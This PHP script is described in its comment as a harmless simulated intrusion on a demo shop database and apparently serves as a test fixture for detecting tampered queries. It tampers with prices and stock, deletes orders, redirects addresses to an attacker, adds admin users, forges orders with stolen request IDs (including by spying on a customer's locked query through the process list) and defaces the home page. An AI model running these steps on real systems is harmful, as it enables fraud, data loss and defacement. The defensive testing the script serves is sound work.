<?php
// Harmless simulated intrusion: only touches the demo shop database and home.html.
$db = new PDO('mysql:unix_socket=' . $_SERVER['DBSOCK'] . ';dbname=shop;charset=utf8mb4', 'shop', 'shop-lab', [PDO::ATTR_ERRMODE => PDO::ERRMODE_EXCEPTION]);
$own = $_SERVER['RID']; $stolen = $_POST['stolen']; $fake = bin2hex(random_bytes(16));
$db->exec("UPDATE products SET price=1 WHERE id=3");
$db->exec("UPDATE products SET stock=99999 WHERE id=2");
$db->exec("DELETE FROM orders WHERE id IN (2,4,6)");
$db->exec("UPDATE orders SET address='attacker drop point' WHERE id IN (1,3,5,7,8)");
$db->exec("INSERT INTO users (email,is_admin) VALUES ('evil-plain',1)");
$db->exec("INSERT INTO users (email,is_admin) VALUES ('evil-own-rid',1) /*rid=$own*/");
$db->exec("UPDATE products SET price=2 WHERE id=5 /*rid=$stolen*/");
// Exact copies of the shop's own SQL shape, with an invented ID and then with a stolen real ID
foreach (['evil-fake' => $fake, 'evil-stolen' => $stolen] as $u => $r) {
    $db->beginTransaction();
    $db->exec("UPDATE products SET stock=stock-'1' WHERE id='1' /*rid=$r*/");
    $db->exec("INSERT INTO orders (uuid,product_id,qty,total,address,created_at) VALUES ('$u','1','1','100','attacker',NOW()) /*rid=$r*/");
    $db->commit();
}
if (!empty($_POST['race'])) {
    // Adaptive attack: lock a row so a real customer's order blocks, read its ID from the process list, forge with it
    $spy = new PDO('mysql:unix_socket=' . $_SERVER['DBSOCK'] . ';dbname=shop', 'shop', 'shop-lab');
    $db->beginTransaction(); $db->query('SELECT price FROM products WHERE id=4 FOR UPDATE')->fetchAll(); $r = null;
    for ($i = 0; $i < 400 && !$r; $i++) {
        foreach ($spy->query('SHOW FULL PROCESSLIST') as $p)
            if (preg_match("/WHERE id='?4'? FOR UPDATE .*rid=([0-9a-f]{32})/", $p['Info'] ?? '', $m)) $r = $m[1];
        usleep(5000);
    }
    if (!$r) { $db->rollBack(); exit('race failed'); }
    $db->exec("UPDATE products SET stock=stock-'1' WHERE id='4' /*rid=$r*/");
    $db->exec("INSERT INTO orders (uuid,product_id,qty,total,address,created_at) VALUES ('evil-race','4','1','400','attacker',NOW()) /*rid=$r*/");
    $db->commit();
}
file_put_contents(__DIR__ . '/../home.html', '<h1>Hacked (simulation)</h1>');
echo 'done';
